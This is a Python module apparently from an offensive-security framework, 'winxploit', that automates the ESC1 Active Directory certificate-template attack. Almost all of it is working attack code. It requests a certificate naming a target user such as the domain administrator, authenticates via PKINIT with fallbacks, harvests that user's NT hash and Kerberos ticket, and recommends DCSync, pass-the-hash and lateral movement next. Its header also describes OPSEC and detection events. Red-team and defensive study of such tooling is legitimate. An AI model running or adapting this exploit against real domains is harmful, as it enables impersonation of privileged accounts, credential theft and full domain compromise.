"""
winxploit.modules.ad.adcs.esc1 - ESC1: Enrollee Supplies SAN
==============================================================

Exploits **ESC1** -- a misconfigured certificate template where the
enrollee is allowed to specify a Subject Alternative Name (SAN) in
the certificate request, combined with an EKU that permits client
authentication.

**Vulnerability conditions** (all must be true):

1. The template has ``CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`` set in
   ``msPKI-Certificate-Name-Flag``.
2. The template has an EKU that enables authentication:
   - Client Authentication (1.3.6.1.5.5.7.3.2)
   - Smart Card Logon (1.3.6.1.4.1.311.20.2.2)
   - PKINIT Client Authentication (1.3.6.1.5.2.3.4)
   - Any Purpose (2.5.29.37.0)
   - No EKU (SubCA-style)
3. Manager approval is not required.
4. Authorized signatures required is 0.
5. The attacker has enrollment permissions on the template.

**Attack flow**:

1. Enumerate the vulnerable template to confirm conditions.
2. Request a certificate using the vulnerable template, specifying the
   target user's UPN in the SAN field (e.g., ``administrator@corp.local``).
3. The CA issues the certificate with the attacker-controlled SAN.
4. Use the certificate for PKINIT authentication to obtain the target
   user's TGT and NT hash.

**OPSEC Considerations**:

- A certificate enrollment event (Event ID 4887) is generated on the CA.
- The certificate is stored in the CA database with the attacker's
  enrollment identity.
- PKINIT authentication generates Kerberos events (4768, 4769).
- OPSEC rating: MEDIUM -- standard certificate request, but the SAN
  mismatch may trigger alerts in mature environments.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg


class ESC1Module(BaseModule):
    """Exploit ESC1: request a certificate with an attacker-controlled SAN
    to impersonate any domain user.

    The enrollee-supplies-subject flag allows specifying an arbitrary UPN
    in the certificate request.  Combined with a client-authentication
    EKU, this certificate can be used to authenticate as the target user.

    Typical usage::

        use ad/adcs/esc1
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TEMPLATE_NAME VulnTemplate
        set TARGET_USER administrator@corp.local
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/adcs/esc1"
    description = (
        "ESC1 -- enrollee-supplies-subject abuse to request a certificate "
        "with an arbitrary SAN for domain user impersonation"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Certificate enrollment event (Event ID 4887) on the CA",
        "Certificate stored in CA database with attacker identity",
        "PKINIT Kerberos authentication events (4768, 4769)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name (e.g. corp-CA)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Vulnerable certificate template name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user UPN to impersonate (e.g. administrator@corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme for Certipy",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that the template is vulnerable to ESC1."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            template_name = self.get_option("TEMPLATE_NAME")
            for tpl in find_result.vulnerable_templates:
                if tpl.template_name.lower() == template_name.lower():
                    is_esc1 = any("ESC1" in v.upper() for v in tpl.vulnerabilities)
                    if is_esc1:
                        return CheckResult.likely_vulnerable(
                            confidence=0.95,
                            details=(
                                f"Template '{template_name}' is vulnerable to ESC1: "
                                f"enrollee supplies subject with client auth EKU"
                            ),
                        )
                    # Template is vulnerable but not necessarily to ESC1
                    if tpl.enrollee_supplies_subject and tpl.client_authentication:
                        return CheckResult.likely_vulnerable(
                            confidence=0.85,
                            details=(
                                f"Template '{template_name}' has enrollee-supplies-subject "
                                f"and client authentication EKU (likely ESC1)"
                            ),
                        )

            # Template not found in vulnerable list -- check if it exists at all
            for tpl in find_result.templates:
                if tpl.template_name.lower() == template_name.lower():
                    return CheckResult.not_vulnerable(
                        details=(
                            f"Template '{template_name}' exists but is not "
                            f"vulnerable to ESC1"
                        ),
                    )

            return CheckResult(
                vulnerable=False,
                confidence=0.7,
                details=f"Template '{template_name}' not found in ADCS enumeration",
                requirements=[f"Template '{template_name}' must exist and be enabled"],
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"Check failed: {exc}",
                requirements=["Certipy must be installed and accessible"],
            )

    async def run(self, session: Any) -> ModuleResult:
        """Exploit ESC1 to obtain a certificate and credentials for the
        target user."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        template_name = self.get_option("TEMPLATE_NAME")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append("  ESC1 -- Enrollee Supplies Subject Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  CA:            {ca_name}")
        output_lines.append(f"  Template:      {template_name}")
        output_lines.append(f"  Target user:   {target_user}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # ------------------------------------------------------------------
            # Step 1: Request certificate with target UPN in SAN
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Requesting certificate with target UPN in SAN ...")
            output_lines.append(f"[*]   CA:       {ca_name}")
            output_lines.append(f"[*]   Template: {template_name}")
            output_lines.append(f"[*]   UPN:      {target_user}")
            output_lines.append("")

            req_result = await wrapper.req(
                session,
                ca=ca_name,
                template=template_name,
                upn=target_user,
                scheme=scheme,
                key_size=2048,
            )

            if req_result.errors:
                for err in req_result.errors:
                    output_lines.append(f"[!] {err}")

            if not req_result.success:
                return ModuleResult.failure(
                    error=(
                        f"Certificate request failed for template '{template_name}'. "
                        f"Errors: {'; '.join(req_result.errors) if req_result.errors else 'Unknown'}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Certificate obtained successfully!")
            if req_result.pfx_path:
                output_lines.append(f"[+]   PFX file: {req_result.pfx_path}")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=req_result.pfx_path,
                    action=ArtifactAction.CREATED,
                    description=f"ESC1 certificate for {target_user}",
                ))
            if req_result.certificate_thumbprint:
                output_lines.append(
                    f"[+]   Thumbprint: {req_result.certificate_thumbprint}"
                )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Validate certificate before authentication
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Validating obtained certificate ...")

            if not req_result.pfx_path:
                output_lines.append(
                    "[-] No PFX file path found -- cannot proceed with authentication"
                )
                return ModuleResult.failure(
                    error="Certificate was issued but PFX path could not be determined",
                    output="\n".join(output_lines),
                )

            pfx_check = CertipyWrapper.validate_pfx(req_result.pfx_path)
            if pfx_check.errors:
                for err in pfx_check.errors:
                    output_lines.append(f"[!] PFX validation: {err}")
            if pfx_check.key_size:
                output_lines.append(
                    f"[*]   Key: {pfx_check.key_type} {pfx_check.key_size} bits"
                )
            if pfx_check.subject:
                output_lines.append(f"[*]   Subject: {pfx_check.subject}")
            if pfx_check.expired:
                output_lines.append("[!] WARNING: Certificate is expired")
            if pfx_check.weak_key:
                output_lines.append(
                    f"[!] WARNING: Key size {pfx_check.key_size} bits is below 2048"
                )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 3: Authenticate with certificate via PKINIT
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 3: Authenticating with certificate via PKINIT ...")

            auth_result = await wrapper.auth(
                session,
                pfx=req_result.pfx_path,
                domain=domain,
                dc_ip=self.get_option("RHOST"),
            )

            if auth_result.errors:
                for err in auth_result.errors:
                    output_lines.append(f"[!] {err}")

            if auth_result.success:
                output_lines.append("[+] PKINIT authentication successful!")

                if auth_result.nt_hash:
                    output_lines.append(
                        f"[+]   NT hash: {auth_result.nt_hash}"
                    )
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or target_user,
                        value=auth_result.nt_hash,
                        source=f"ESC1 PKINIT via template '{template_name}'",
                    ))

                if auth_result.ccache_path:
                    output_lines.append(
                        f"[+]   ccache: {auth_result.ccache_path}"
                    )
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description=f"Kerberos TGT ccache for {target_user}",
                    ))
            else:
                output_lines.append(
                    "[-] PKINIT authentication failed -- attempting fallback methods ..."
                )
                # Try Schannel / LDAP shell fallback
                fallback_result = await wrapper._try_schannel_auth(
                    session, req_result.pfx_path, auth_result
                )
                if not fallback_result.success:
                    fallback_result = await wrapper._try_ldap_shell_auth(
                        session, req_result.pfx_path, fallback_result
                    )
                if fallback_result.success:
                    output_lines.append(
                        "[+] Fallback authentication succeeded!"
                    )
                    auth_result = fallback_result
                    if auth_result.nt_hash:
                        output_lines.append(
                            f"[+]   NT hash: {auth_result.nt_hash}"
                        )
                        credentials.append(CredentialInfo(
                            cred_type="ntlm_hash",
                            domain=domain,
                            username=auth_result.username or target_user,
                            value=auth_result.nt_hash,
                            source=f"ESC1 Schannel/LDAP fallback via '{template_name}'",
                        ))
                else:
                    output_lines.append(
                        "[-] All authentication methods failed -- "
                        "certificate may still be valid for manual use"
                    )

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC1 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append("  Certificate obtained: Yes")
            output_lines.append(
                f"  PKINIT auth:          {'Success' if auth_result.success else 'Failed'}"
            )
            if auth_result.nt_hash:
                output_lines.append(
                    f"  NT hash:              {auth_result.nt_hash}"
                )
            output_lines.append("")
            output_lines.append("  Next steps:")
            output_lines.append("    - Use NT hash for pass-the-hash attacks")
            output_lines.append("    - Use TGT for Kerberos-based lateral movement")
            output_lines.append("    - Run DCSync if target is a Domain Admin")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC1 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC1",
                "ca_name": ca_name,
                "template_name": template_name,
                "target_user": target_user,
                "certificate_obtained": req_result.success,
                "pfx_path": req_result.pfx_path,
                "pkinit_success": auth_result.success,
                "nt_hash": auth_result.nt_hash,
                "ccache_path": auth_result.ccache_path,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=[
                "credential/kerberos/dcsync",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    def _build_wrapper(self) -> CertipyWrapper:
        """Construct a CertipyWrapper from current module options.

        Validates all string options through ``sanitize_command_arg`` to
        reject command-injection payloads before they reach shell execution.
        """
        # Validate inputs to reject injection payloads early
        target = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        sanitize_command_arg(target)
        sanitize_command_arg(domain)
        sanitize_command_arg(username)
        if password:
            sanitize_command_arg(password)
        if ntlm_hash:
            sanitize_command_arg(ntlm_hash)

        return CertipyWrapper(
            target=target,
            domain=domain,
            username=username,
            password=password,
            ntlm_hash=ntlm_hash,
        )
